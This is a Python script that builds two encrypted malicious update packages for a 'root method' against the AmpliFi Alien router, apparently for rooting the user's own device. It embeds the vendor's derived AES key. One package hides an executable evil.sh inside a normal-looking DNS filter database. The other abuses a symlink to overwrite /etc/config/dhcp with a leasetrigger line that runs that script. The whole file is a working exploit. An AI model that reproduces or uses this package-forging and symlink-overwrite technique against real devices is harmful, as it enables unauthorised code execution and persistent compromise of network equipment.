#!/usr/bin/env python3
"""Build the two filterdns packages used by the AmpliFi Alien root method.

Run A: a normal-looking dns-filter-db package whose extracted DB includes
       tools/evil.sh (payload.sh, mode 0755).
Run B: a package with a package.plain -> /etc/config/dhcp symlink. Its
       decrypted payload is the supplied dhcp config with a leasetrigger line
       added.

Both packages are encrypted with the AES-256-CBC key derived from the stock
dns-filter-db-lib.sh obfuscation (iterations=6144).

Usage:
  python3 make_pkgs.py --dhcp-base ./dhcp.orig \
      --version-a 9.9.9 --version-b 9.9.10

Outputs: build/pkgA.bin, build/pkgB.bin (ready to serve), plus intermediates.
Requires: openssl in PATH.
"""
import argparse
import hashlib
import io
import os
import re
import shutil
import subprocess
import sys
import tarfile
import tempfile

HERE = os.path.dirname(os.path.abspath(__file__))
DEFAULT_KEY = (
    "QbBMhmDvVQ4ffV1INfGAXasZPk0pXNsvA375QTeEmTI4cWEpdtRyq0A8v6xcHGZgxN"
    "HeRHQg4v3NcIGepaO0GqYvDXWSzm2vLRVfXbsDmga5rjYnlo0sp4UaGTOSM7vsd939J"
    "txRwkLsnZ0K422KTMpfxQKAs9A10MTMjlIIVpgcXVOaTncRQX8kX4XEVHnQbeAuKyGf"
    "zHgNKv0xES5EPNBNHF5Soddt4Qy9hUonzsuw4NYo2rrwmxTh9IwS2YNtewIv1o"
)


def extract_key(path):
    """Extract the derived key from a stock dns-filter-db-lib.sh file."""
    lines = open(path, encoding="utf-8").read().splitlines()
    start = next(i for i, l in enumerate(lines) if l.strip().startswith('KEY="'))
    raw = ""
    i = start
    while i < len(lines):
        line = lines[i].strip()
        if i == start:
            line = line.split('KEY="', 1)[1]
        if line.endswith('"'):
            raw += line[:-1]
            break
        if line.endswith("\\"):
            raw += line[:-1]
        else:
            raw += line
        i += 1
    parts = re.split(r"[|.-]", raw)
    if len(parts) < 5:
        raise ValueError("unexpected KEY format in dns-filter-db-lib.sh")
    return "Q%s5%s2%s7%sx%so" % (parts[1], parts[4], parts[3], parts[2], parts[0])


def tarinfo(name, size=0, mode=0o644, typ=tarfile.REGTYPE, linkname=""):
    ti = tarfile.TarInfo(name)
    ti.size = size
    ti.mode = mode
    ti.type = typ
    ti.linkname = linkname
    ti.mtime = 0
    return ti


def make_tar_gz(entries):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w:gz", format=tarfile.USTAR_FORMAT) as tf:
        for name, data, mode in entries:
            tf.addfile(tarinfo(name, len(data), mode), io.BytesIO(data))
    return buf.getvalue()


def make_tar(entries=None, symlinks=None):
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w", format=tarfile.USTAR_FORMAT) as tf:
        for name, data, mode in entries or []:
            tf.addfile(tarinfo(name, len(data), mode), io.BytesIO(data))
        for name, target in symlinks or []:
            tf.addfile(tarinfo(name, 0, 0o777, tarfile.SYMTYPE, target))
    return buf.getvalue()


def encrypt(plain, key):
    with tempfile.TemporaryDirectory(prefix="filterdns-pkg-") as td:
        kf = os.path.join(td, "key")
        pf = os.path.join(td, "package.plain")
        ef = os.path.join(td, "package.enc")
        with open(kf, "w", encoding="utf-8", newline="\n") as f:
            f.write(key + "\n")
        with open(pf, "wb") as f:
            f.write(plain)
        subprocess.run(
            ["openssl", "enc", "-aes-256-cbc", "-md", "sha256", "-iter", "6144",
             "-salt", "-kfile", kf, "-in", pf, "-out", ef],
            check=True,
        )
        return open(ef, "rb").read()


def build_run_a(payload, version, key):
    db = make_tar_gz([
        ("version", (version + "\n").encode(), 0o644),
        ("blacklists/ads", b"example.com\n", 0o644),
        ("tools/evil.sh", payload, 0o755),
    ])
    digest = hashlib.sha256(db).hexdigest()
    plain = make_tar([
        ("db", db, 0o644),
        ("sha256sum", f"{digest}  db\n".encode(), 0o644),
    ])
    enc = encrypt(plain, key)
    outer = make_tar([("package.enc", enc, 0o644)])
    return plain, outer, digest


def build_run_b(dhcp_base, version, key):
    text = dhcp_base
    marker = b"config odhcpd 'odhcpd'\n"
    if marker not in text:
        raise ValueError("base dhcp config has no \"config odhcpd 'odhcpd'\" section")
    idx = text.index(marker)
    insert_at = idx + len(marker)
    opt = b"\toption leasetrigger '/tmp/dns-filter-db/tools/evil.sh'\n"
    seg_end = text.find(b"\nconfig ", insert_at)
    if seg_end == -1:
        seg_end = len(text)
    segment = text[insert_at:seg_end]
    if b"leasetrigger" in segment:
        lines = segment.split(b"\n")
        lines = [b"\toption leasetrigger '/tmp/dns-filter-db/tools/evil.sh'"
                 if b"leasetrigger" in l else l for l in lines]
        new = text[:insert_at] + b"\n".join(lines) + text[seg_end:]
    else:
        new = text[:insert_at] + opt + text[insert_at:]
    if not new.endswith(b"\n"):
        new += b"\n"
    enc = encrypt(new, key)
    outer = make_tar(
        [("package.enc", enc, 0o644)],
        symlinks=[("package.plain", "/etc/config/dhcp")],
    )
    return new, outer


def main():
    ap = argparse.ArgumentParser(description=__doc__,
                                 formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--dhcp-base", required=True,
                    help="your router's original /etc/config/dhcp file")
    ap.add_argument("--version-a", default="9.9.9",
                    help="filterdns version for Run A (must differ from router dfv)")
    ap.add_argument("--version-b", default="9.9.10",
                    help="filterdns version for Run B (must differ from Run A)")
    ap.add_argument("--payload", default=os.path.join(HERE, "payload.sh"))
    ap.add_argument("--key", default=None,
                    help="override the derived AES key (default: stock 4.0.8 key)")
    ap.add_argument("--lib-sh", default=None,
                    help="extract the key from a stock dns-filter-db-lib.sh instead")
    ap.add_argument("--out", default=os.path.join(HERE, "..", "build"))
    args = ap.parse_args()

    key = args.key or (extract_key(args.lib_sh) if args.lib_sh else DEFAULT_KEY)
    payload = open(args.payload, "rb").read()
    dhcp_base = open(args.dhcp_base, "rb").read()
    out = os.path.abspath(args.out)
    os.makedirs(out, exist_ok=True)

    plain_a, outer_a, digest = build_run_a(payload, args.version_a, key)
    open(os.path.join(out, "plainA.bin"), "wb").write(plain_a)
    open(os.path.join(out, "pkgA.bin"), "wb").write(outer_a)

    plain_b, outer_b = build_run_b(dhcp_base, args.version_b, key)
    open(os.path.join(out, "plainB.bin"), "wb").write(plain_b)
    open(os.path.join(out, "pkgB.bin"), "wb").write(outer_b)

    print(f"[+] Run A: version={args.version_a} payload={len(payload)}B "
          f"pkgA={len(outer_a)}B db_sha256={digest}")
    print(f"[+] Run B: version={args.version_b} plainB={len(plain_b)}B pkgB={len(outer_b)}B")
    print(f"[+] wrote {out}/pkgA.bin and {out}/pkgB.bin")


if __name__ == "__main__":
    try:
        main()
    except Exception as exc:  # noqa: BLE001
        print(f"[-] ERROR: {type(exc).__name__}: {exc}", file=sys.stderr)
        sys.exit(1)
